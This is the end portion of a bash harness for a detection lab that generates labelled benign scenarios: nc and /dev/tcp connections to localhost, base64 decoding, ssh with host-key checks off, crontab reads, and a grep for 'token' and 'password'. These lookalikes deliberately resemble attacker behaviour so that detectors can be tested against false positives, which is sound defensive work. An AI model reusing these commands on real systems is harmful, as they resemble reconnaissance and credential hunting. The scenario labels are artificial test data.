diff) cp "$C" "$C.new"; echo 'debug=false' >> "$C.new"; diff -u "$C" "$C.new" >/dev/null; mv "$C.new" "$C";;
vim) vim -es -c '%s/prod/staging/' -c wq "$C";; esac
_w 3
EOF
}

def user_shell interactive 0 - "nav,grep,vim@vim"
body_user_shell() { cat <<'EOF'
case $V in
nav) sudo -u "$U" bash -lc 'cd ~; ls -la; find . -maxdepth 2 >/dev/null; cat .bashrc | head -5 >/dev/null';;
grep) sudo -u "$U" bash -lc 'cd ~; grep -c . .bashrc >/dev/null; grep -rl PATH --include=.* . 2>/dev/null | head -3 >/dev/null';;
vim) sudo -u "$U" bash -lc "echo hi > /var/tmp/$H.txt; vim -es -c 'wq' /var/tmp/$H.txt";; esac
_w 4
EOF
}

def b64_benign lookalike 0 - "roundtrip,decode_view,openssl@openssl,py@python3"
body_b64_benign() { cat <<'EOF'
case $V in
roundtrip) base64 /etc/os-release > "/var/tmp/$H.b64"; base64 -d "/var/tmp/$H.b64" > "/var/tmp/$H.txt"; diff -q /etc/os-release "/var/tmp/$H.txt" >/dev/null;;
decode_view) echo 'aGVsbG8gd29ybGQ=' | base64 -d >/dev/null;;
openssl) openssl base64 -in /etc/hostname | openssl base64 -d >/dev/null;;
py) python3 -c "import base64;d=open('/etc/hostname','rb').read();assert base64.b64decode(base64.b64encode(d))==d";; esac
_w 3
EOF
}

def nc_health lookalike 0 - "nc_pair@nc,nc_z@nc,devtcp"
pre_nc_health() { [[ $V == nc_pair ]] || start_http; }
body_nc_health() { cat <<'EOF'
case $V in
nc_pair) { nc -l 127.0.0.1 "$HP" || nc -l -p "$HP"; } >/dev/null 2>&1 & p=$!; _w 1; echo ping | nc -w 2 127.0.0.1 "$HP" >/dev/null 2>&1; _w 1; kill "$p" 2>/dev/null; wait;;
nc_z) nc -z -w 1 127.0.0.1 "$HP";;
devtcp) exec 3<>"/dev/tcp/127.0.0.1/$HP"; printf 'GET / HTTP/1.0\r\n\r\n' >&3; cat <&3 >/dev/null; exec 3>&-;; esac
_w 3
EOF
}

def monitor_loop sysadmin 0 - "proc,cat_proc,ps_loop"
body_monitor_loop() { cat <<'EOF'
for i in {1..12}; do
  case $V in
  proc) read -r _ < /proc/loadavg; while read -r _; do :; done < /proc/meminfo;;
  cat_proc) cat /proc/net/tcp /proc/stat /proc/loadavg >/dev/null;;
  ps_loop) ps -eo pid,pcpu,comm --sort=-pcpu | head -5 >/dev/null;; esac
  _w 1
done
EOF
}

def ssh_benign lookalike 0 - "single@ssh,keygen@ssh-keygen,keyscan@ssh-keyscan"
body_ssh_benign() { cat <<'EOF'
case $V in
single) ssh -o BatchMode=yes -o ConnectTimeout=2 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null 127.0.0.1 true >/dev/null 2>&1;;
keygen) ssh-keygen -q -t ed25519 -N '' -f "/var/tmp/$H-k"; ssh-keygen -lf "/var/tmp/$H-k.pub" >/dev/null;;
keyscan) ssh-keyscan -T 2 127.0.0.1 >/dev/null 2>&1;; esac
_w 3
EOF
}

def cron_read lookalike 0 - "cron_list,timers@systemctl,journal_cron@journalctl"
body_cron_read() { cat <<'EOF'
{
case $V in
cron_list) crontab -l -u "$U"; cat /etc/crontab; ls -l /etc/cron.d /etc/cron.hourly;;
timers) systemctl list-timers --no-pager; systemctl list-unit-files --type=timer --no-pager;;
journal_cron) journalctl -u cron -n 20 --no-pager;; esac
} >/dev/null 2>&1
_w 3
EOF
}

def admin_touch sysadmin 0 - "touch_new,touch_now,touch_c"
body_admin_touch() { cat <<'EOF'
F=/var/tmp/$H.t
case $V in
touch_new) touch "$F"; ls -l "$F" >/dev/null;;
touch_now) : > "$F"; touch -d now "$F";;
touch_c) touch -c "$F" /var/tmp/$H.none;; esac
_w 2
EOF
}

def sec_status_search lookalike 0 - "status@systemctl,pgrep,grep_proj,timers@systemctl"
body_sec_status_search() { cat <<'EOF'
{
case $V in
status) systemctl is-active rsyslog; systemctl is-enabled ufw; systemctl status cron --no-pager;;
pgrep) pgrep -a sshd; pgrep -l rsyslogd;;
grep_proj) mkdir -p "/var/tmp/$H-p/src"; printf 'token = os.environ["T"]\npassword_field = 1\n' > "/var/tmp/$H-p/src/a.py"; grep -rn 'token\|password' "/var/tmp/$H-p/src"; find "/var/tmp/$H-p" -name '*.py';;
timers) systemctl list-timers --no-pager;; esac
} >/dev/null 2>&1
_w 3
EOF
}

# ---- extra / blind scenarios -------------------------------------------------------------
if [[ $SET == blind ]]; then SCEN=(); fi
# shellcheck disable=SC1090
[[ -n $EXTRA ]] && source "$EXTRA"

# ---- run ---------------------------------------------------------------------------------
for r in $(seq 1 "$REPEAT"); do
  for s in "${SCEN[@]}"; do
    IFS='|' read -r name family label expected variants <<<"$s"
    [[ -n $ONLY && $ONLY != "$name" && $ONLY != "$family" ]] && continue
    pick "$variants" || { echo "[$r] $name: no usable variant (missing tools), skipped" >&2; continue; }
    printf -v R '%04x%04x' "$RANDOM" "$RANDOM"; H=.$R
    LP=$((20000 + RANDOM % 10000)); HP=$((30000 + RANDOM % 10000))
    SRV=/var/tmp/${H}srv; CUR=$name
    tag=$([[ $label == 1 ]] && echo atk || echo ben); exe=/opt/ctlab/$tag-$name
    declare -F "pre_$name" >/dev/null && "pre_$name"
    { printf '#!/bin/bash\nV=%q H=%q R=%q U=%q UH=%q LP=%q HP=%q SRV=%q\n%s\n' \
        "$V" "$H" "$R" "$U" "$UH" "$LP" "$HP" "$SRV" "$PRELUDE"; "body_$name"; } > "$exe"
    chmod 755 "$exe"
    echo "[$r] $name ($V)"; st=$(now_ms)
    timeout -k 3 27 "$exe" >> "$OUT/run.log" 2>&1 || true; en=$(now_ms)
    finish
    echo "$name,$label,$expected,$st,$en,$r,$family,$V" >> "$LOG"; sleep "$GAP"
  done
done
echo "log: $LOG"
